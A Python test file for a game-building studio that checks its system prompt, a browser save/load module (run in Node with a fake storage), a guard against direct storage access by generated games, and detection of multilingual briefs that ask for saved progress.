        repo = {f.path: f.content for f in B._patch(s, ('t', 'en', 'n', MINIMAL))}
        stage = B.FreeProbeExecutor(lambda page, files=None: dict({'ok': True, 'findings': []}, **self.result(None)))
        stage.state = s
        rep = stage.execute(repository=repo, spec=None)
        self.assertFalse(rep.passed)
        self.assertIn('missing_move_control', rep.failures[0].message)
        for brief in ('משחק ירי', 'משחק ריצה: לוחצים על המסך כדי לקפוץ', "בלי ג'ויסטיק"):
            s.request = brief
            self.assertTrue(stage.execute(repository=repo, spec=None).passed, brief)


class ThePromptTellsTheModelTheTwoRules(unittest.TestCase):
    def test_a_counter_is_one_variable_and_never_past_its_total(self):
        self.assertIn('HONEST WORDS', PR.SYSTEM)
        self.assertIn('N never passes M', PR.SYSTEM)

    def test_the_prompt_names_the_counter_helper_and_not_the_spaced_form(self):
        self.assertIn('Studio.counter(n, total)', PR.SYSTEM)
        self.assertIn('REVERSED inside right-to-left text', PR.SYSTEM)
        self.assertNotIn('"stage N / M"', PR.SYSTEM)
        self.assertIn('N counts from 1', PR.SYSTEM)
        self.assertIn('it says "stage N" alone', PR.SYSTEM)
        self.assertIn('A screen that says "stage 3 / 2" is a bug the customer sees at once.', PR.SYSTEM)

    def test_the_prompt_says_how_to_declare_a_joystick(self):
        self.assertIn("controls: { move: 'stick' }", PR.SYSTEM)
        self.assertIn('a game without one is refused', PR.SYSTEM)

    def test_the_hills_rule_says_where_to_draw_them(self):
        self.assertIn('draw them first (after the sky, before every sprite and before the ground)', PR.SYSTEM)

    def test_the_ground_is_drawn_with_the_floor_helper_and_a_bare_post_is_forbidden(self):
        # an owner's build (2026-12-21): the floor was a flat band with diagonal lines and a brown bar stood in it
        self.assertIn('A.floor(c, g, top, bottom', PR.SYSTEM)
        self.assertIn('never with fillRect or a flat gradient band', PR.SYSTEM)
        self.assertIn('Never draw a bare vertical bar, post or pillar', PR.SYSTEM)
        art = (ROOT / 'omni_prod/game_free/art.js').read_text(encoding='utf-8')
        self.assertRegex(art, r'floor: floor, lamp: lamp')
        self.assertNotIn('Math.random', art)

    def test_hills_are_backdrop_and_the_play_area_stays_clear(self):
        self.assertIn('hills are BACKDROP', PR.SYSTEM)
        self.assertIn('keep the play area', PR.SYSTEM)


if __name__ == '__main__':
    unittest.main()


# ---- progress on the device: g.save / g.load (omni_prod/game_free/save.js, run here in node with a fake storage; the browser half is test_game_free_browser.py)
import subprocess  # noqa: E402

from omni_prod.game_free import probe as _P  # noqa: E402

_NODE_HARNESS = r'''
const fs = require('fs'), vm = require('vm');
const ctx = { window: {} }; vm.createContext(ctx);
vm.runInContext(fs.readFileSync(process.argv[1], 'utf8'), ctx);
const K = ctx.window.StudioSave;
function store(opts) { opts = opts || {}; const m = new Map(); if (opts.init) Object.keys(opts.init).forEach(k => m.set(k, opts.init[k]));
  return { m: m, get: function () { if (opts.deny) throw new Error('denied'); return { getItem: k => m.has(k) ? m.get(k) : null,
    setItem: (k, v) => { if (opts.noWrite) throw new Error('quota'); m.set(k, String(v)); } }; } }; }
const out = {};
%s
console.log(JSON.stringify(out));
'''


def node(body: str) -> dict:
    r = subprocess.run(['node', '-e', _NODE_HARNESS % body, str(ROOT / 'omni_prod/game_free/save.js')], capture_output=True, text=True, timeout=60)
    assert r.returncode == 0, r.stderr[-800:]
    return json.loads(r.stdout.strip().splitlines()[-1])


class TheSaveOfProgress(unittest.TestCase):
    def test_what_is_saved_comes_back_in_a_new_visit_under_the_games_own_entry(self):
        r = node("""const s = store(); const a = K.create(s.get, 'ליגת הכוכבים');
          out.saved = a.save('season', { round: 5, table: [3, 1, 4], name: 'שלום' }); out.keys = Array.from(s.m.keys());
          const b = K.create(s.get, 'ליגת הכוכבים'); out.back = b.load('season', null); out.missing = b.load('nope', 'fallback'); out.hits = b.stats().hits;""")
        self.assertTrue(r['saved'])
        self.assertEqual(r['keys'], ['studio-save-ליגת הכוכבים'])
        self.assertEqual(r['back'], {'round': 5, 'table': [3, 1, 4], 'name': 'שלום'})
        self.assertEqual((r['missing'], r['hits']), ('fallback', 1))

    def test_a_save_over_64_kb_is_refused_loudly_and_never_cut(self):
        r = node("""const s = store(); const a = K.create(s.get, 't'); a.save('keep', 'old');
          out.big = a.save('big', 'x'.repeat(70000)); out.err = a.stats().error; out.rejected = a.stats().rejected; out.stored = s.m.get(a.name);
          let lo = 0, hi = 70000; while (lo < hi) { const mid = (lo + hi + 1) >> 1; const t = K.create(store().get, 'edge'); if (t.save('k', 'a'.repeat(mid))) lo = mid; else hi = mid - 1; }
          const e = store(); const t2 = K.create(e.get, 'edge'); out.edgeOk = t2.save('k', 'a'.repeat(lo)); out.edgeLen = e.m.get(t2.name).length; out.edgeNext = K.create(store().get, 'edge').save('k', 'a'.repeat(lo + 1));
          out.cap = K.CAP;""")
        self.assertFalse(r['big'])
        self.assertIn('64 KB', r['err'])
        self.assertEqual(r['rejected'], 1)
        self.assertEqual(r['stored'], '{"keep":"\\"old\\""}', 'a refused save leaves the entry as it was')
        self.assertEqual(r['cap'], 65536)
        self.assertTrue(r['edgeOk'])
        self.assertEqual(r['edgeLen'], 65536, 'the largest save that is kept is exactly the cap')
        self.assertFalse(r['edgeNext'])

    def test_a_bad_key_or_a_value_that_is_not_json_is_refused_and_counted(self):
        r = node("""const s = store(); const a = K.create(s.get, 't'); const cyc = {}; cyc.me = cyc; const res = {};
          [['', 1], ['a b', 1], ['x'.repeat(41), 1], [7, 1], ['ok', undefined], ['ok', function () {}], ['ok', cyc], ['__proto__x y', 1]].forEach((c, i) => { res[i] = a.save(c[0], c[1]); });
          out.res = res; out.stats = a.stats(); out.stored = s.m.size; out.fine = a.save('x'.repeat(40), [1]); out.dotted = a.save('a.b-c_1', null);""")
        self.assertTrue(all(v is False for v in r['res'].values()), r['res'])
        self.assertEqual(r['stats']['rejected'], 8)
        self.assertEqual(r['stored'], 0)
        self.assertTrue(r['stats']['error'].startswith('g.save:'))
        self.assertTrue(r['fine'] and r['dotted'])

    def test_a_game_never_reads_another_games_entry(self):
        r = node("""const s = store(); const a = K.create(s.get, 'Game A'), b = K.create(s.get, 'Game B');
          a.save('k', 1); out.b = b.load('k', -1); b.save('k', 2); out.a = a.load('k', -1); out.keys = Array.from(s.m.keys()).sort();
          out.a2 = K.create(s.get, 'Game A').load('k', -1);""")
        self.assertEqual((r['b'], r['a'], r['a2']), (-1, 1, 1))
        self.assertEqual(r['keys'], ['studio-save-Game A', 'studio-save-Game B'])

    def test_private_mode_is_a_flag_not_a_crash(self):
        r = node("""const d = store({ deny: true }); const a = K.create(d.get, 't'); out.okAtStart = a.state.ok;
          out.saved = a.save('season', { r: 2 }); out.back = a.load('season', null); out.okAfter = a.state.ok;
          const q = store({ noWrite: true }); const b = K.create(q.get, 't'); out.okBefore = b.state.ok; out.saved2 = b.save('k', 1); out.okAfter2 = b.state.ok; out.back2 = b.load('k', 0);
          const good = store(); const c = K.create(good.get, 't'); c.save('k', 1); out.okGood = c.state.ok;""")
        self.assertFalse(r['okAtStart'])
        self.assertFalse(r['saved'])
        self.assertEqual(r['back'], {'r': 2}, 'the game still works for this visit, from memory')
        self.assertTrue(r['okBefore'] and not r['okAfter2'] and not r['saved2'])
        self.assertEqual(r['back2'], 1)
        self.assertTrue(r['okGood'])

    def test_the_probes_replays_never_reach_the_device_and_start_from_the_same_state(self):
        r = node("""const s = store(); const a = K.create(s.get, 't'); a.save('n', 1); a.persist(false);
          a.save('n', 99); a.replay(); out.afterReplay = a.load('n', 0); out.device = s.m.get(a.name); a.save('n', 5); a.replay(); out.again = a.load('n', 0);
          a.persist(true); out.live = a.load('n', 0); out.deviceAfter = s.m.get(a.name);""")
        self.assertEqual(r['afterReplay'], 1)
        self.assertEqual(r['again'], 1)
        self.assertEqual(r['device'], '{"n":"1"}')
        self.assertEqual((r['live'], r['deviceAfter']), (1, '{"n":"1"}'))

    def test_a_damaged_entry_is_ignored_not_trusted(self):
        r = node("""const n = 'studio-save-t'; const a = K.create(store({ init: { [n]: '{not json' } }).get, 't'); out.garbage = a.load('k', 'fb');
          const b = K.create(store({ init: { [n]: '[1,2]' } }).get, 't'); out.array = b.load('0', 'fb');
          const c = K.create(store({ init: { [n]: JSON.stringify({ good: '1', num: 5, 'bad key': '2' }) } }).get, 't'); out.keys = c.stats().keys; out.good = c.load('good', 0); out.num = c.load('num', 'fb');""")
        self.assertEqual((r['garbage'], r['array'], r['num']), ('fb', 'fb', 'fb'))
        self.assertEqual((r['keys'], r['good']), (['good'], 1))

    def test_the_kit_uses_this_file_and_the_best_score_key_is_unchanged(self):
        from omni_prod.game_free import assemble
        self.assertIn('StudioSave', STUDIO)
        self.assertLess(STUDIO.index('root.StudioSave = '), STUDIO.index('SAVE_KIT.create('), 'save.js comes before the kit that calls it')
        self.assertEqual(assemble.KIT_FILES, ('art.js', 'physics.js', 'save.js', 'studio.js'))
        kit = (ROOT / 'omni_prod/game_free/studio.js').read_text(encoding='utf-8')
        self.assertIn("bestKey = 'studio-best-' + (def.title || '').slice(0, 40)", kit)         # games built before keep their best score
        self.assertIn('localStorage.setItem(bestKey, String(g.best))', kit)

    def test_the_guard_still_refuses_every_direct_storage_and_accepts_the_kits_save(self):
        for what in ('localStorage.setItem("a", "b")', 'sessionStorage.x = 1', 'indexedDB.open("x")', 'caches.open("x")', 'window.localStorage'):
            found = check_code(with_line(what))
            self.assertTrue(any('storage' in f for f in found), (what, found))
        self.assertTrue(any('g.save(key, value)' in f for f in check_code(with_line('localStorage.x = 1'))), 'the refusal names the way that is allowed')
        self.assertEqual(check_code(with_line("var s = g.load('season', { round: 1 }); g.save('season', s); c.save(); c.restore(); g.saveOk;")), [])

    def test_the_prompt_teaches_the_api_and_its_limits(self):
        for word in ('g.save(key, value)', 'g.load(key, fallback)', 'g.saveOk', 'g.saveNote', '64 KB', 'g.saveError', 'season'):
            self.assertIn(word, PR.API)
        self.assertIn('progress goes through g.save / g.load', PR.API)
        for member in ('save', 'load', 'saveOk', 'saveNote', 'saveError', 'saveCap'):
            self.assertRegex(STUDIO, rf'\bg\.{member}\b|\b{member}\s*:')

    def test_an_old_save_is_completed_from_the_fallback_and_a_save_of_another_kind_is_not_used(self):
        r = node("""const s = store({ init: { 'studio-save-t': JSON.stringify({ season: '{"round":7}', n: '5', list: '"x"', deep: '{"a":{"b":1}}', nul: 'null' }) } }); const a = K.create(s.get, 't');
          out.merged = a.load('season', { round: 1, table: [], teams: { n: 14, names: [] } });          // an old shape: the keys it lacks come from the fallback
          out.deep = a.load('deep', { a: { b: 0, c: [1] }, d: 2 });
          out.kind = a.load('n', 'five'); out.list = a.load('list', []); out.objForNum = a.load('season', 3); out.nul = a.load('nul', { x: 1 }); out.noshape = a.load('season', null);
          const fb = { round: 1, table: [] }; const got = a.load('season', fb); got.table.push(9); out.fallbackUntouched = JSON.stringify(fb); out.stats = a.stats();""")
        self.assertEqual(r['merged'], {'round': 7, 'table': [], 'teams': {'n': 14, 'names': []}})
        self.assertEqual(r['deep'], {'a': {'b': 1, 'c': [1]}, 'd': 2})
        self.assertEqual((r['kind'], r['list'], r['objForNum'], r['nul']), ('five', [], 3, {'x': 1}), 'a saved value of another kind is never used')
        self.assertEqual(r['noshape'], {'round': 7}, 'no fallback shape: the saved value as it is')
        self.assertEqual(r['fallbackUntouched'], '{"round":1,"table":[]}', 'the merge copies; the game\'s fallback is never written into')
        self.assertGreaterEqual(r['stats']['mismatched'], 4)
        self.assertGreaterEqual(r['stats']['hits'], 4, 'a completed old save counts as found')

    def test_a_game_that_cannot_start_on_what_it_loaded_restarts_in_memory_and_the_device_keeps_its_save(self):
        r = node("""const s = store({ init: { 'studio-save-t': JSON.stringify({ season: '{"round":7}' }) } }); const a = K.create(s.get, 't'); const before = s.m.get('studio-save-t');
          a.recover(true, 'boom at table[0].gd'); out.during = a.load('season', { round: 1 }); out.saved = a.save('season', { round: 1 }); out.deviceDuring = s.m.get('studio-save-t') === before;
          a.recover(false); out.after = a.load('season', { round: 0 }); out.stats = a.stats(); a.save('season', { round: 2 }); out.deviceAfter = s.m.get('studio-save-t');
          a.recover(true, 'second'); out.firstErrorKept = a.stats().init_error; a.recover(false);""")
        self.assertEqual(r['during'], {'round': 1}, 'while the game starts again, g.load answers the fallback')
        self.assertFalse(r['saved'], 'a save during the restart is held in memory and says so: it is NOT on the device')
        self.assertTrue(r['deviceDuring'], 'the old entry is still there')
        self.assertEqual(r['after'], {'round': 1}, 'the restart\'s own save is what the game now holds in memory')
        self.assertEqual((r['stats']['recovered'], r['stats']['init_error']), (1, 'boom at table[0].gd'))
        self.assertEqual(r['deviceAfter'], '{"season":"{\\"round\\":2}"}', 'a save after the restart, when the player really plays, replaces the old entry')
        self.assertEqual(r['firstErrorKept'], 'boom at table[0].gd')

    def test_a_saved_list_of_rows_is_completed_row_by_row_and_a_load_is_always_a_copy(self):
        r = node("""const s = store({ init: { 'studio-save-t': JSON.stringify({ table: '[{"name":"a","pts":3},{"name":"b"}]', nums: '[1,2]', empty: '[{"x":1}]', ctor: '{"constructor":1,"__proto__":2,"k":3}' }) } }); const a = K.create(s.get, 't');
          out.rows = a.load('table', [{ name: '', pts: 0, gd: 0 }]);                 // rows saved by an older version lack gd
          out.plainList = a.load('nums', [0]); out.emptyFallback = a.load('empty', []); out.mixed = a.load('table', [{ name: '', rows: [1] }]);
          out.badRow = a.load('nums', [{ name: '' }]); out.stats = a.stats();
          const fb = { n: 1, list: [1] }; const got = a.load('absent', fb); got.list.push(2); out.fbUntouched = JSON.stringify(fb); out.copyOfMissing = got !== fb;
          const c = a.load('ctor', { k: 0 }); out.ctorKeys = Object.keys(c).sort(); out.protoOwn = Object.prototype.hasOwnProperty.call(c, '__proto__');""")
        self.assertEqual(r['rows'], [{'name': 'a', 'pts': 3, 'gd': 0}, {'name': 'b', 'pts': 0, 'gd': 0}])
        self.assertEqual(r['plainList'], [1, 2])
        self.assertEqual(r['emptyFallback'], [{'x': 1}], 'an empty fallback list leaves the saved list as it is')
        self.assertEqual(r['mixed'][1], {'name': 'b', 'rows': [1]})
        self.assertEqual(r['badRow'], [1, 2], 'a row of another kind than the fallback row is kept as saved, never swapped for a template row')
        self.assertGreaterEqual(r['stats']['mismatched'], 1)
        self.assertEqual((r['fbUntouched'], r['copyOfMissing']), ('{"n":1,"list":[1]}', True))
        self.assertEqual(r['ctorKeys'], ['k'])
        self.assertFalse(r['protoOwn'])

    def test_the_first_restart_keeps_one_backup_of_the_old_entry_that_is_never_overwritten_and_is_outside_the_cap(self):
        r = node("""const orig = JSON.stringify({ season: '{"round":9}' }); const s = store({ init: { 'studio-save-t': orig } }); const a = K.create(s.get, 't');
          a.recover(true, 'bug on old data'); a.recover(false); out.bak = s.m.get('studio-backup-t'); out.keys = a.stats().keys; out.hasBackup = a.stats().backup;
          a.save('season', { round: 1 }); out.entryAfter = s.m.get('studio-save-t'); out.bakAfter = s.m.get('studio-backup-t');
          s.m.set('studio-save-t', JSON.stringify({ season: '{"round":2}' })); const b = K.create(s.get, 't'); b.recover(true, 'again'); b.recover(false); out.bakStill = s.m.get('studio-backup-t');
          // a game that saves 40 KB keeps saving 40 KB after a restart that copied a 40 KB entry
          const big = 'x'.repeat(40000); const s2 = store({ init: { 'studio-save-t': JSON.stringify({ k: JSON.stringify(big) }) } }); const c = K.create(s2.get, 't'); c.recover(true, 'e'); c.recover(false);
          out.bigSaveAfterBackup = c.save('k', big); out.bigBackupLen = (s2.m.get('studio-backup-t') || '').length;
          // a foreign backup value of 70 KB (another tool, an older kit) blocks nothing
          const s3 = store({ init: { 'studio-backup-t': 'z'.repeat(70000) } }); const d = K.create(s3.get, 't'); out.saveWithForeignBackup = d.save('k', big);
          // an entry over the cap gets no copy and says so
          const s4 = store({ init: { 'studio-save-t': 'q'.repeat(70000) } }); const e = K.create(s4.get, 't'); e.recover(true, 'x'); e.recover(false); out.skipped = e.stats().backup_skipped; out.noCopy = s4.m.has('studio-backup-t');
          const rp = K.create(store({ init: { 'studio-save-t': orig } }).get, 't'); rp.persist(false); rp.recover(true, 'x'); out.replayBackup = rp.stats().backup;
          const n1 = K.create(store().get, 'bak-t'); n1.save('k', 1); out.protoName = n1.name; out.backupNameOfT = 'studio-backup-t';""")
        self.assertEqual(r['bak'], '{"season":"{\\"round\\":9}"}', 'the copy is the entry exactly as the device held it')
        self.assertEqual(r['keys'], ['season'], 'the game never sees the backup')
        self.assertTrue(r['hasBackup'])
        self.assertEqual(r['entryAfter'], '{"season":"{\\"round\\":1}"}', 'the player plays and saves: the entry is replaced')
        self.assertEqual(r['bakAfter'], r['bak'], 'the backup keeps the old season')
        self.assertEqual(r['bakStill'], r['bak'], 'a later restart does not overwrite it')
        self.assertTrue(r['bigSaveAfterBackup'], 'a 40 KB save still works after a restart that copied a 40 KB entry: the backup is outside the 64 KB')
        self.assertGreater(r['bigBackupLen'], 40000)
        self.assertTrue(r['saveWithForeignBackup'], 'a foreign 70 KB backup value blocks no save')
        self.assertTrue(r['skipped'] and not r['noCopy'], 'an entry over the cap gets no copy and the stats say so')
        self.assertFalse(r['replayBackup'], 'a restart inside the probe\'s replays writes no backup to the device')
        self.assertNotEqual(r['protoName'], r['backupNameOfT'], 'no game entry can be a backup key: the prefixes differ')
        self.assertTrue(r['protoName'].startswith('studio-save-') and r['backupNameOfT'].startswith('studio-backup-'))

    def test_a_refused_write_says_why_in_save_error(self):
        r = node("""const q = K.create(store({ noWrite: true }).get, 't'); out.ok = q.save('k', 1); out.err = q.state.error; out.flag = q.state.ok;
          const good = K.create(store().get, 't'); good.save('k', 1); out.goodErr = good.state.error;""")
        self.assertFalse(r['ok'])
        self.assertIn('browser refused the write', r['err'])
        self.assertFalse(r['flag'])
        self.assertEqual(r['goodErr'], '')

    def test_the_key_proto_is_refused_and_a_damaged_entry_is_not_private_mode(self):
        r = node("""const s = store(); const a = K.create(s.get, 't'); out.proto = a.save('__proto__', 1); out.stored = s.m.size; out.err = a.stats().error;
          const d = K.create(store({ init: { 'studio-save-t': '{broken' } }).get, 't'); out.damagedOk = d.state.ok; out.shape = K.create(store({ init: { 'studio-save-t': '[1]' } }).get, 't').state.ok;
          const p = K.create(store({ init: { 'studio-save-t': JSON.stringify({ '__proto__': '1', k: '2' }) } }).get, 't'); out.keys = p.stats().keys;
          const q = K.create(store({ noWrite: true }).get, 't'); q.save('k', 1); out.writeFailed = q.stats().write_failed; out.writeRejected = q.stats().rejected;""")
        self.assertFalse(r['proto'])
        self.assertEqual(r['stored'], 0)
        self.assertIn('__proto__', r['err'])
        self.assertTrue(r['damagedOk'] and r['shape'], 'a damaged entry on a working storage is not private mode')
        self.assertEqual(r['keys'], ['k'])
        self.assertEqual((r['writeFailed'], r['writeRejected']), (1, 0), 'a write the browser refused is counted apart from the game\'s own refusals')

    def test_a_blank_and_a_saved_start_can_be_shown_to_the_game(self):
        r = node("""const s = store(); const a = K.create(s.get, 't'); a.save('n', 5); out.text = a.text(); a.useSaved('{}'); out.blank = a.load('n', 0); a.replay(); out.blank2 = a.load('n', 0);
          a.useSaved(out.text); out.back = a.load('n', 0); a.save('z', 1); out.device = s.m.get(a.name);""")
        self.assertEqual((r['text'], r['blank'], r['blank2'], r['back']), ('{"n":"5"}', 0, 0, 5))
        self.assertEqual(r['device'], '{"n":"5"}', 'showing the game a state never writes the device')

    def test_the_kit_takes_the_save_module_before_the_game_runs_and_the_page_no_longer_holds_it(self):
        kit = (ROOT / 'omni_prod/game_free/studio.js').read_text(encoding='utf-8')
        self.assertIn('var SAVE_KIT = window.StudioSave;', kit)
        self.assertIn('delete window.StudioSave', kit)
        self.assertNotIn('window.StudioSave.create', kit)
        for what in ('var real = StudioSave.create;', 'StudioSave.create = function () {}', 'window.StudioSave', 'this.StudioSave'):
            self.assertTrue(any('handles are not for the game' in f for f in check_code(with_line(what))), what)

    def test_the_prompt_says_the_shape_can_change(self):
        self.assertIn('FULL current shape as the fallback', PR.API)


class TheBriefThatAsksForSavedProgress(unittest.TestCase):
    def result(self, static_save=False, saves=0, static_load=False):
        return {'ok': True, 'findings': [], 'measures': {'computer': {'save': {'static_save': static_save, 'static_load': static_load,
                                                                             'calls': {'saves': saves, 'loads': 0, 'hits': 0, 'rejected': 0}, 'round_trip': 'not_needed'}}}}

    ASKS = ('משחק ליגת כדורגל, עונה של 26 מחזורים, התקדמות נשמרת במכשיר', 'העונה נשמרת ואפשר להמשיך מאיפה שעצרתי', 'שמירת התקדמות במכשיר', 'המשחק ישמור את הליגה',
            'המשחק צריך לזכור באיזה שלב אני', 'שמירת שלבים שעברתי', 'התקדמות השחקן נשמרת', 'שלבים נשמרים',
            'a season game where progress is saved on the device', 'it should save my league', 'remembers my progress', 'keeps the progress between visits', 'saves where I left off',
            'continue where I left off', 'Store my progress', 'keep track of my league standings', "the player's progress is saved",
            'يتم حفظ تقدم الموسم على الجهاز', 'حفظ التقدم بين الجلسات', 'Progress should persist', 'שהמשחק ישמור לי את הליגה', 'My progress should carry over between visits',
            'שיהיה אפשר להמשיך את העונה אחר כך')
    NOT_ASKS = ('The goalkeeper saves penalties all season long', 'Save the princess from the dragon', 'Save the world in 10 levels', 'Remember: the league has 14 teams', 'לזכור את הכללים של הליגה',
                'שמירה על הכדור במשך העונה', 'Each level has a save point', 'משחק פנדלים עם שוער שומר על השער', 'שומר השער נשמר בזיכרון של הקבוצה', 'שמור על הכדור', 'שומר הליגה נלחם בעונת הקיץ',
                'המשחק מציג שיא', 'save the princess', 'The hero must save the league', 'a high score table', '',
                'Save your team from relegation this season', 'שומרים את הטבלה? לא צריך', 'save my progress? no need', 'without saving progress', 'בלי לשמור התקדמות', 'no saving, no progress screen', "don't save the league", 'بدون حفظ التقدم')

    def test_the_words_of_a_brief_that_wants_progress_kept(self):
        for brief in self.ASKS:
            self.assertTrue(_P.wants_saved_progress(brief), brief)

    def test_a_brief_that_does_not_ask_or_refuses_is_not_judged(self):
        for brief in self.NOT_ASKS:
            self.assertFalse(_P.wants_saved_progress(brief), brief)

    def test_a_keeping_word_alone_is_not_an_ask_and_a_negated_one_is_not_judged(self):
        self.assertFalse(_P.wants_saved_progress('it saves the day and keeps the fans happy'))
        self.assertTrue(_P.wants_saved_progress('progress is saved, but not the score'))
        self.assertFalse(_P.wants_saved_progress('not saving my progress'))
        self.assertFalse(_P.wants_saved_progress('the game must never store my data'))

    def test_a_game_that_never_calls_g_save_is_refused_and_one_that_has_the_call_is_not(self):
        brief = 'ליגה עם עונה שלמה, התקדמות נשמרת במכשיר'
        found = _P.missing_save(brief, self.result())
        self.assertEqual([f['kind'] for f in found], ['save_missing'])
        self.assertIn('g.save', found[0]['message'])
        self.assertEqual(_P.missing_save(brief, self.result(static_save=True)), [])                # the call is in the code, the bot only never reached it
        self.assertEqual(_P.missing_save(brief, self.result(saves=2)), [])
        self.assertEqual(_P.missing_save('משחק ריצה מהיר', self.result()), [])                      # nothing was asked
        self.assertEqual(_P.missing_save(brief, {'ok': True, 'findings': [], 'measures': {}}), [])  # no measure: nothing to judge

    def test_the_step_refuses_a_game_that_misses_it_and_names_the_fix(self):
        s = B.FreeState(build_id='b')
        s.request = 'ליגה עם עונה, התקדמות נשמרת במכשיר'
        repo = {f.path: f.content for f in B._patch(s, ('t', 'en', 'n', MINIMAL))}
        res = dict({'ok': True, 'findings': []}, **self.result())
        stage = B.FreeProbeExecutor(lambda page, files=None: res)
        stage.state = s
        rep = stage.execute(repository=repo, spec=None)
        self.assertFalse(rep.passed)
        self.assertIn('save_missing', rep.failures[0].message)
        s.request = 'משחק ריצה'
        self.assertTrue(stage.execute(repository=repo, spec=None).passed)

    def test_a_save_call_is_told_from_the_canvas_save_and_from_words(self):
        code = _P._code_words("""// g.save('x', 1) in a comment
          var t = "we g.save('y', 2) here"; c.save(); c.restore(); /* g.load('z', 1) */ var u = 'g.load("q", 1)';""")
        self.assertFalse(_P._SAVE_CALL.search(code) or _P._LOAD_CALL.search(code), code)
        real = _P._code_words("g.state.s = g.load('season', {}); g.save('season', g.state.s); game.save(k, v);")
        self.assertTrue(_P._SAVE_CALL.search(real) and _P._LOAD_CALL.search(real))
